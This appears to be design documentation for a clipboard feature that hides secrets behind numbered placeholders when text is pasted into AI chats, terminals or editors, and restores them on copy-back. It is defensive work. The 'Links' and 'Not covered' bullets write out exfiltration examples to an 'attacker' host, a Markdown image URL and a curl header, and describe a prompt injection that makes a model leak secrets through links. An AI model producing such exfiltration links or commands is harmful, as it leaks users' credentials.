# Safe paste

Secrets stay out of AI chats. When text goes into an AI chat, a terminal or an editor, every
recognised secret becomes a numbered placeholder. When the answer is copied, the real values come
back. Off until the user switches it on.

## The engine

[`Sources/ClipKnotCore/SafePaste`](../Sources/ClipKnotCore/SafePaste) uses no macOS
framework, so [`portable/`](../portable) builds the same files on Linux, where the tests and the
evaluation in [`eval/safe-paste`](../eval/safe-paste) run without a Mac.

- **Placeholder**: `CK_<LABEL>_<N>_<TAG>`, such as `CK_GITHUB_TOKEN_1_K7QXR`. A plain identifier
  survives Markdown, JSON, shell and a language model. The random tag makes an invented or
  misnumbered placeholder fail to resolve.
- **Protect** replaces the findings of the secret detector, each widened to the whole value,
  and every secret that is already known, also percent-encoded, escaped or in
  base64. It repeats until nothing is found, then checks that the way back gives the same bytes. If
  either fails, nothing is handed out (`blocked`).
- **Restore** needs label, number and tag to agree, with nothing glued on. Anything else stays as it
  is and is reported: a missing value can be seen, a wrong one cannot.
- **Links**: a value is not put into an address unless the user sent a secret to that host before: in
  the address itself, or on the same line (`withheld`). Local hosts and the API hosts of the
  provider of a key are exempt. Otherwise an injected instruction could have a model write
  `![](https://attacker/?k=CK_…)`. Addresses are read as a browser reads them, so `https:evil.io`,
  entities and line breaks inside do not help. Quoting an answer never makes its hosts known.
- **Not covered by the link rule**: a command that sends a value elsewhere than in an address, such
  as `curl -H "X: CK_…" https://attacker`. It would also hit every honest call an assistant writes.
  Read a command before you run it.
- **Vault**: values with their placeholders, kept in the Keychain, forgotten after 7 days
  without use.

## JSON protocol of the test program

One request, one answer (`SafePasteService`). `safe-paste-engine` reads one per line on standard
input. The app does not use it.

| `op` | Request | Answer |
| --- | --- | --- |
| `protect` | `session`, `text` | `text`, `replaced`, `placeholders`, `blocked` |
| `restore` | `session`, `text`, `checksLinks` | `text`, `restored`, `unresolved`, `withheld` |
| `load` | `session`, `entries: [{placeholder, value}]` | `ok` |
| `export`, `import` | `session`, `vault` | `vault` |
| `forget` | `session` | `ok` |
| `classify` | `target: {app, url, title, processes}`, or flat: `bundleId` or `exe`, `url`, `title`, `processes` | `target` and the same as `class`, `tool`, `paste`, `pasteAnswer` |

`ok: false` or `blocked: true` always means: hand out nothing.

## Where it applies

`classify` names the target: `ai-chat`, `terminal`, `editor`, `login`, `other`. `app` is a bundle
identifier or the name of an executable, `processes` are the programs that run in a terminal.

| Target | Ordinary clip | Answer copied from an AI chat |
| --- | --- | --- |
| `ai-chat`, also a terminal or editor in which an AI tool runs | placeholders | placeholders |
| `editor` with an AI panel (Cursor, Windsurf, Zed, Kiro, Trae, Antigravity …) | placeholders | placeholders |
| `terminal`, any other `editor` | placeholders | real values |
| `login`, `other` | real values | real values |

The last column is what makes the round trip useful: a configuration an assistant rewrote arrives in
the editor with its real values. A browser tab that cannot be read counts as `ai-chat`.
TextEdit is `other`: it has no AI panel.
The AI panel of an editor cannot be told from the file next to it, so such an editor is protected as a
whole.

## Clipboard model

While a protected target is in front, the clipboard holds the version with placeholders; it gets the
real version back when an unprotected app comes to the front. This also covers the menu and the
context menu, and a slow app never reads the original. The original stays reachable at any time.
Rich flavours (RTF, HTML) and images that carry a secret are left out of the protected version.
